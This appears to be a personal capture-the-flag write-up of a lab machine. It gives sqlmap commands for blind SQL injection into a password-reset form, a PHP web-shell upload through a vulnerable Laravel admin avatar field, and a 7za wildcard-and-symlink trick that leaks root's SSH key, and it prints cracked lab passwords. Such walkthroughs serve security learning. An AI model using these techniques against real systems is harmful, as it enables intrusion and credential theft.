
IP: 10.129.151.56

nmap

![](<images/Pasted image 20261216171342.png>)

website:

![](<images/Pasted image 20261216171629.png>)

clicking on the admin on the top right we can see another vhost that we can add to /etc/host

![](<images/Pasted image 20261216171706.png>)


![](<images/Pasted image 20261216171811.png>)

doing admin:admin

we get page expire which is interesting

![](<images/Pasted image 20261216171839.png>)



we can register a user and log in to keep enumerating

![](<images/Pasted image 20261216172046.png>)


after doing some google while the page expire looked interesting and custom it actually isn't custom its a default error page for Laravel which is a PHP framework

fuzzing comes back bare and empty on both vhost we can try sqlmap see if any of the login forms are sql injectable

after a ton of testing and a little bit of crying, we can find that the reset password form is vulnerable to a boolean-Based blind sqli attack
```bash
sqlmap -r forget.txt --batch -p email --level 5 --risk 3 
```

![](<images/Pasted image 20261216182947.png>)

(Note: the forget.txt is just the POST request caputered using burpsuit)

we can enumarate the databases now

```bash
sqlmap -r forget.txt --batch -p email --level 5 --risk 3 --technique=B --dbms=mysql --dbs
```

![](<images/Pasted image 20261216183142.png>)

we see usage_blog might interest us so we can dump the tables

```bash
sqlmap -r forget.txt --batch -p email --level 5 --risk 3 --technique=B --dbms=mysql -D usage_blog --tables
```

![](<images/Pasted image 20261216183422.png>)

we got some interesting tables we can look at, we can focus on admin_users and users see if we get hashes

```bash
sqlmap -r forget.txt --batch -p email --level 5 --risk 3 --technique=B --dbms=mysql -D usage_blog -T admin_users --dump
```

![](<images/Pasted image 20261216184506.png>)

we are able to get the administrator hash and we can attampt to crack it

and we get the administrator password

![](<images/Pasted image 20261216184647.png>)

Administrator:whatever1

those creds dont get us in but we can dump the users table see if we got other users we can log in as

![](<images/Pasted image 20261216185746.png>)

we get 1 more user who looks like signed in twice and judging by the hash might be different passwords


![](<images/Pasted image 20261216185939.png>)

we get raj's password

raj:xander

looking back we also have admin's remember token which we can test to see if we need to to log in

admin:kThXIKu7GhLpgwStz7fCFxjDomCYS1SmPpxwEkzv1Sdzva0qLYaDhllwrsLT

admin with the remember token did not work

we can attemp raj

after doing some research on the box we find out that my instance was broken and I was supposed to be able to log in as the admin with his password


a quick reset of the box and we can log in as admin 


![](<images/Pasted image 20261216190759.png>)

doing some research we can see that the encore/lavarel-admin dependency is vulnerable to a arbritary file upload on the avatar upload on settings we can look up a POC to understand what its doing

we can upload a shell.php and trigger it by reloading the page (i think) or loading the following endpoint /uploads/images/shell.php, mine popped somewhere between me uploading it, loading the upload path and reloading the settings page


but we get a shell as dash
![](<images/Pasted image 20261216192948.png>)



looking at /home we can see that our target now is xander

![](<images/Pasted image 20261216193039.png>)

we also have a home directory so we can check whats in there us

and we actually get user flag

![](<images/Pasted image 20261216193138.png>)


we can drop our own ssh key insdie .ssh to have a better terminal than a revshell terminal



## PrivEsc

enumarting the box we can find a .env file with creds for the DB 

![](<images/Pasted image 20261216193716.png>)

staff:s3cr3t_c0d3d_1uth

that doesnt help us much because its the database we already dump we can try and see if there is password reuse on xander and dash, and we can see that is not the case

![](<images/Pasted image 20261216194229.png>)

port 33060 looks interesting might be a secondary sql database, I dont know

running ss again we can see that we missed a port

![](<images/Pasted image 20261216200214.png>)

for some reason it didnt show, most likely because the monit job wasnt running but we can portward that port with ssh and open it in our browser

![](<images/Pasted image 20261216200307.png>)

and we can see that we need more credentials


we can actually find the credentials for the monit program in dash's home directory

![](<images/Pasted image 20261216201240.png>)


```notes
admin:3nc0d3d_pa$$w0rd
```

and we can access the monit service

![](<images/Pasted image 20261216201349.png>)

we can find the monit version in the top right monit 5.31.0

we can test the monit password for xander and we can see that we can log in as him

so now we got: 

```notes
xander:3nc0d3d_pa$$w0rd
```

and we can see that xander can run usage_management as root

![](<images/Pasted image 20261216201801.png>)


we can run and see what happens 

![](<images/Pasted image 20261216201832.png>)

running strings we can read the readable text in the binary and since we know project back up is the only one that works we can look at the following line

```bash
/usr/bin/7za a /var/backups/project.zip -tzip -snl -mmt -- *
```

doing research we can see that the command is vulnerable to a wildcard spare tricks

so the way I understand this to work is that the * wildcard is not technically part of the 7za command what its doing is that its feeding everything past /var/www/html straight to the 7za command and compressing everything, How can we take advantage of this?

we can create any file we want to read with a @ sign in front it then create that same file again without the @ sign and symlink it to the real file we want to read, what that does is the the @ file tells 7z to read the contents of the normal file that its symlinked to the real file. that sound confusing AF but here are the steps. to take control of root, we want to steal his private ssh key so thats the file we are targeting

```bash
# creat @file
touch -- @id_rsa
```

with the @ file we then make a symlink of the same name file but without the @ sign

```bash
ln -s /root/.ssh/id_rsa id_rsa
```

then if its not in the /var/www/html diretory we move it and run the binary

```bash
sudo /usr/bin/usage_management
```


so because 7z trips when reading through the symlink it will output the contents of the file in its stderr

![](<images/Pasted image 20261216205233.png>)

we can then copy the key, remove the ': No more files'

and we can take control of root

![](<images/Pasted image 20261216205328.png>)

![](<images/Pasted image 20261216205344.png>)

